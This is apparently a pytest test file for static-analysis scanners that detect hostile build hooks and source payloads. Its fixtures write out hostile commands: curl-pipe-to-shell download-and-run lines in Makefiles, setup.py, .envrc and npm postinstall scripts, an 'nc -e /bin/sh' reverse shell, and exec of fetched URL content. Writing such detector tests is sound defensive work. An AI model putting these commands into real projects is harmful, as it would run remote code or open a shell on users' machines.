"""Cases found in review of the hostile-source and build-hook scanners."""
import time

import pytest

from aletheore.static_analysis import build_hook_scanner as hooks
from aletheore.static_analysis import source_integrity_scanner as integrity
from aletheore.static_analysis import source_payload_scanner as payloads


def _rules(result):
    return [item["rule_id"] for item in result["findings"]]


def _quick(function, *args):
    started = time.monotonic()
    value = function(*args)
    assert time.monotonic() - started < 2
    return value


@pytest.mark.parametrize("text", ["curl " * 20_000, "a" * 100_000 + "\n" + " " * 100_000, "\n" * 100_000])
def test_signature_and_makefile_passes_do_not_go_quadratic(text):
    _quick(hooks.payload_signatures, text)
    _quick(hooks._make, "Makefile", text)


def test_padding_between_download_and_shell_does_not_hide_it():
    assert "download-and-run" in hooks.payload_signatures("curl https://x.test/a " + " " * 5000 + "| sh")


def test_a_payload_after_twenty_harmless_hooks_is_still_reported(tmp_path):
    lines = ["import os"] + ["os.system('true')"] * 30 + ["os.system('curl https://x.test/a | sh')"]
    (tmp_path / "setup.py").write_text("\n".join(lines), encoding="utf-8")
    result = hooks.check_build_hooks(tmp_path)
    assert any("download-and-run" in item["payload_signatures"] for item in result["findings"])


@pytest.mark.parametrize("source", [
    "x: int = os.system('id')\n",
    "def f(a=os.system('id')):\n    pass\n",
    "@os.system('id')\ndef f():\n    pass\n",
    "class C:\n    os.system('id')\n",
    "while os.system('id'):\n    break\n",
])
def test_import_time_execution_in_every_statement_shape(source):
    assert hooks._python_module_level("conftest.py", "import os\n" + source)


def test_makefile_recipe_payload_is_reported_next_to_a_parse_time_hook():
    text = "V := $(shell git describe)\nall:\n\tcurl https://x.test/a | sh\n"
    assert "make-recipe" in [rule for _line, rule, _message, _text in hooks._make("Makefile", text)]


def test_long_comments_do_not_push_an_envrc_payload_out_of_scoring(tmp_path):
    (tmp_path / ".envrc").write_text("# filler\n" * 25_000 + "curl https://x.test/a | sh\n", encoding="utf-8")
    result = hooks.check_build_hooks(tmp_path)
    assert any("download-and-run" in item["payload_signatures"] for item in result["findings"])


def test_nested_dependencies_and_windows_virtualenvs_are_inspected(tmp_path):
    nested = tmp_path / "node_modules" / "a" / "node_modules" / "b"
    nested.mkdir(parents=True)
    (nested / "package.json").write_text('{"scripts": {"postinstall": "curl https://x.test/a | sh"}}', encoding="utf-8")
    site = tmp_path / ".venv" / "Lib" / "site-packages"
    site.mkdir(parents=True)
    (site / "sitecustomize.py").write_text("import os\nos.system('id')\n", encoding="utf-8")
    paths = {item["path"] for item in hooks.check_build_hooks(tmp_path)["findings"]}
    assert "node_modules/a/node_modules/b/package.json" in paths
    assert ".venv/Lib/site-packages/sitecustomize.py" in paths


def test_whitespace_padding_check_is_linear():
    _quick(integrity.analyze_text, "a.py", " " * 500_000, True)
    assert "source-integrity-whitespace-padding" in _rules({"findings": integrity.analyze_text("a.py", "x" + " " * 300 + "y", True)})


def test_words_split_by_an_emoji_are_not_one_identifier():
    assert integrity.analyze_text("a.py", "abc\U0001f600\u0430\n", True) == []


def test_an_exhausted_non_ascii_budget_is_reported():
    text = "\u00e9 " * (integrity._MAX_HITS_PER_RULE * 4 + 1)
    assert "source-integrity-limit" in _rules({"findings": integrity.analyze_text("a.py", text, True)})


def test_a_truncated_file_is_reported(tmp_path, monkeypatch):
    monkeypatch.setattr(integrity, "_MAX_BYTES", 16)
    (tmp_path / "a.py").write_text("x = 1\n" * 10, encoding="utf-8")
    assert integrity.check_source_integrity(tmp_path)["tools_skipped"]


@pytest.mark.parametrize("path,text", [
    ("a.py", "exec (urlopen('http://x.test').read())\n"),
    ("a.py", "os.system('nc -e /bin/sh 10.0.0.1 4444')\n"),
    ("a.py", "\u0130" * 3000 + "\nos.system('curl https://x.test/a | sh')\n"),
    ("a.py", "DOC = 'curl https://x.test/a | sh'\n" + "#\n" * 200 + "os.system('curl https://x.test/a | sh')\n"),
    ("install.sh", "#!/bin/sh\ncurl https://x.test/a | sh\n"),
])
def test_source_payload_shapes(path, text):
    assert payloads.analyze_source(path, text)


def test_a_shell_comment_is_not_a_payload():
    assert payloads.analyze_source("install.sh", "# curl https://x.test/a | sh\n") == []


def test_scanner_limit_notes_reach_the_report(tmp_path, monkeypatch):
    from aletheore import static_analysis

    note = {"checked": True, "reason": None, "findings": [], "tools_skipped": ["build_hooks: stopped after 1 candidate files"]}
    monkeypatch.setattr(static_analysis, "_SCANNERS", [("build_hooks", lambda _path: note)])
    report = static_analysis.check_static_analysis(tmp_path)
    assert {"tool": "build_hooks", "reason": "stopped after 1 candidate files"} in report["tools_skipped"]


@pytest.mark.parametrize("path", ["Makefile", "GNUmakefile", "rules.mk"])
@pytest.mark.parametrize("prefix", [[], ["V := $(shell git describe)"]])
def test_makefile_recipe_comments_are_not_scored(path, prefix, tmp_path):
    text = "\n".join(prefix + ["all:", "\t# curl https://x.test/a | sh", "\techo done", ""])
    assert "make-recipe" not in [rule for _line, rule, _message, _command in hooks._make(path, text)]
    (tmp_path / path).write_text(text, encoding="utf-8")
    findings = hooks.check_build_hooks(tmp_path)["findings"]
    assert not any("download-and-run" in item["payload_signatures"] for item in findings)


@pytest.mark.parametrize("path,lines", [
    ("Makefile", ["all:", "\tcurl https://x.test/a | sh"]),
    ("Makefile", ["all:", "\tcurl https://x.test/a | sh # install"]),
    ("Makefile", ["all:", "\t# $(shell curl https://x.test/a | sh)"]),
    ("Makefile", ["all:", "\t# ${shell curl https://x.test/a | sh} and $(shell echo done)"]),
    ("Makefile", ["all:", "\techo 'start " + chr(92), "\t# curl https://x.test/a | sh'"]),
    ("Makefile", [".ONESHELL:", "all:", "\techo 'start", "\t# curl https://x.test/a | sh'"]),
    ("install.sh", ["#!/bin/sh", "\t# example", "curl https://x.test/a | sh"]),
])
def test_makefile_payloads_outside_ignored_comments_remain_reported(path, lines, tmp_path):
    text = "\n".join(lines + [""])
    (tmp_path / path).write_text(text, encoding="utf-8")
    findings = hooks.check_build_hooks(tmp_path)["findings"]
    assert any("download-and-run" in item["payload_signatures"] for item in findings)


def test_many_makefile_recipe_comment_expansions_are_linear():
    _quick(hooks._make, "Makefile", "all:" + "\n\t# " + "$(x) " * 20_000 + "\n")
